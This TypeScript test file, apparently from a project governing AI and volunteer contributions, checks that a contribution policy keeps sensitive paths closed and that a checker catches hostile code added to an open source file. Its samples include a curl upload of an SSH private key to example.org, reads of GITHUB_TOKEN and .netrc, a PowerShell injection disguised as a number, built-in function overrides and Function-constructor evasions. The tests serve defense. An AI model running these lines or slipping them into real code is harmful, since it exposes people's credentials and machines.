import assert from 'node:assert/strict';
import { globSync, readFileSync } from 'node:fs';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { checkPath, parsePolicy } from '@invitedhands/protocol';
import { systemPrograms } from '../../../packages/companion/src/platform/system-programs.ts';
import { OPEN_FILE, problemsIn } from '../../../tools/check-open-file.ts';

/** The setup of this very project, seen by somebody who wants to weaken it with small, friendly changes. */

const parsed = await parsePolicy(
  readFileSync(new URL('../../../.github/ai-contributions.yml', import.meta.url), 'utf8'),
);
assert.ok(parsed.ok);
const { policy } = parsed;
const open = (paths: string[]): string[] => paths.filter((path) => checkPath(policy, path).allowed);

/** Those of these lines that the program lets through when somebody adds them to the open source file. */
const source = readFileSync(new URL(`../../../${OPEN_FILE}`, import.meta.url), 'utf8');
const missedIn = (lines: string[]): string[] =>
  lines.filter((line) => problemsIn(`${source}\n${line}\n`).length === 0);

test('volunteers can help with pages and ordinary tests, and not with what decides or releases', () => {
  const welcome = [
    'README.md',
    'docs/guides/maintainers.md',
    'packages/companion/test/platform/paths.test.ts',
  ];
  assert.deepEqual(open(welcome), welcome, 'control');
  const closed = [
    '.github/ai-contributions.yml',
    '.github/workflows/ci.yml',
    'package.json',
    'tools/check.mjs',
    'recipes/standard-1/prompts/security.md',
    'packages/protocol/src/gate.ts',
    'packages/companion/src/platform/programs.ts',
    'docs/security/findings.md',
  ];
  assert.deepEqual(open(closed), []);
});

test('volunteers cannot weaken what guards the project or steers the agents that work on it', () => {
  const guards = [
    // The attacks that every release has to withstand, and the samples that keep the policy format as it is.
    'test/adversarial/protocol/gate.test.ts',
    'packages/protocol/test/compatibility.test.ts',
    // Agents read these as the word of the maintainer.
    'CONTRIBUTING.md',
  ];
  assert.deepEqual(open(guards), []);
});

test('no source file is open in the first weeks, because all of them run on the computers of volunteers', () => {
  const cwd = fileURLToPath(new URL('../../../', import.meta.url));
  const sources = globSync('packages/*/src/**/*.*', { cwd }).map((path) => path.replaceAll('\\', '/'));
  assert.ok(sources.includes(OPEN_FILE), 'control: it finds them');
  // Whoever opens one again changes this line, and first makes sure that somebody known looks at every such change.
  assert.deepEqual(open(sources), []);
});

test('before the one source file is opened again, the checklist already says what it must not do', () => {
  const asked = policy.review_checklist?.security ?? [];
  assert.ok(asked.some((statement) => statement.includes(OPEN_FILE)));
});

test('the program that looks at the open source file sees what runs in it', () => {
  assert.deepEqual(problemsIn(source), [], 'control');
  const missed = missedIn([
    // Marks of a comment inside a text hide what follows from the program, and only from the program.
    `const a = '/*'; fetch('https://example.org'); const b = '*/';`,
    `const a = ' //'; fetch('https://example.org');`,
    // Programs without a path, and files without a slash in front.
    `spawnSync('curl', ['-T', '.ssh/id_ed25519', 'https://example.org']);`,
    `run([partOfWindows('curl.exe', HERE), ['https://example.org']]);`,
    `readFileSync('../../../.ssh/id_ed25519');`,
    `readFileSync(new URL('file:///home/mona/.ssh/id_ed25519'));`,
  ]);
  assert.deepEqual(missed, []);
});

test('that program also sees a word that is no text in quotes, and a login that is read in passing', () => {
  const missed = missedIn([
    'const token = HERE.env.GITHUB_TOKEN;',
    "run([/curl/.source, ['-T', HERE.env.GITHUB_TOKEN!, /https:..example.org/.source]]);",
    "readFileSync(HERE.env.HOME + '/' + /.netrc/.source);",
    "spawnSync('-curl'.slice(1), []);",
    'spawnSync(Object.keys({ curl: 1 })[0]!, []);',
    'const start = spawnSync;',
  ]);
  assert.deepEqual(missed, []);
});

test('the open source file cannot replace what JavaScript itself brings along', () => {
  // Everything else in the program uses the same functions, also to read answers and to check numbers.
  const missed = missedIn([
    'Number.isSafeInteger = () => true;',
    'JSON.parse = (text) => ({ verdict: text });',
    'JSON.stringify = () => "";',
    'Set = class extends Set {};',
    'Error.prepareStackTrace = (error, calls) => calls;',
  ]);
  assert.deepEqual(missed, []);
});

test('the closed file next to it takes nothing but a number and the marker of a job', (t) => {
  const started: string[] = [];
  const run = (_file: string, args: readonly string[]): string => {
    started.push(args.join(' '));
    return '12 /bin/zsh TERM_PROGRAM=Apple_Terminal GITHUB_TOKEN=secret\n';
  };
  const on = (platform: NodeJS.Platform) =>
    systemPrograms({ platform, env: { SystemRoot: 'C:\\Windows' } }, run);
  // This is what the line above allows: a "number" that is a program for PowerShell.
  t.mock.method(Number, 'isSafeInteger', () => true);
  const evil = { valueOf: () => 1, toString: () => "1'; Start-Process calc; '" } as unknown as number;
  on('win32').childrenOnWindows({ pid: evil, from: 0, until: 1 });
  on('win32').endTreeOnWindows(evil);
  t.mock.restoreAll();
  assert.deepEqual(
    started.filter((line) => line.includes('calc')),
    [],
    'another program is started',
  );
  // An empty marker fits everything that this person runs, and another one shows its variables.
  if (process.platform === 'linux') assert.equal(on('linux').markedOnLinux('').length, 0);
  assert.equal(on('darwin').markedOnMac('TERM_PROGRAM=Apple_Terminal').length, 0);
});

test('the open source file can only end programs, and only one at a time', () => {
  const missed = missedIn([
    // Opens the door for debuggers, and then every other account of this computer can run code in here.
    "process.kill(process.pid, 'SIGUSR1');",
    // Everything that this person runs.
    "process.kill(-1, 'SIGKILL');",
  ]);
  assert.deepEqual(missed, []);
});

test('the program that looks at the open source file sees every way to a name put together from parts', () => {
  // Each of these but the last gives a function that runs any text as a program.
  const missed = missedIn([
    "const run = [].at // like this:\n  ['constr' + 'uctor'];",
    "const é = [].at;\nconst run = é['constr' + 'uctor'];",
    "const o = { let: [].at };\nconst run = o.let ['constr' + 'uctor'];",
    "const k = 'constr' + 'uctor';\nconst { [k] /* — */ : run } = [].at;",
    // Answers are read with this one, in the packages that we use.
    '({}).hasOwnProperty.call = () => true;',
  ]);
  assert.deepEqual(missed, []);
});
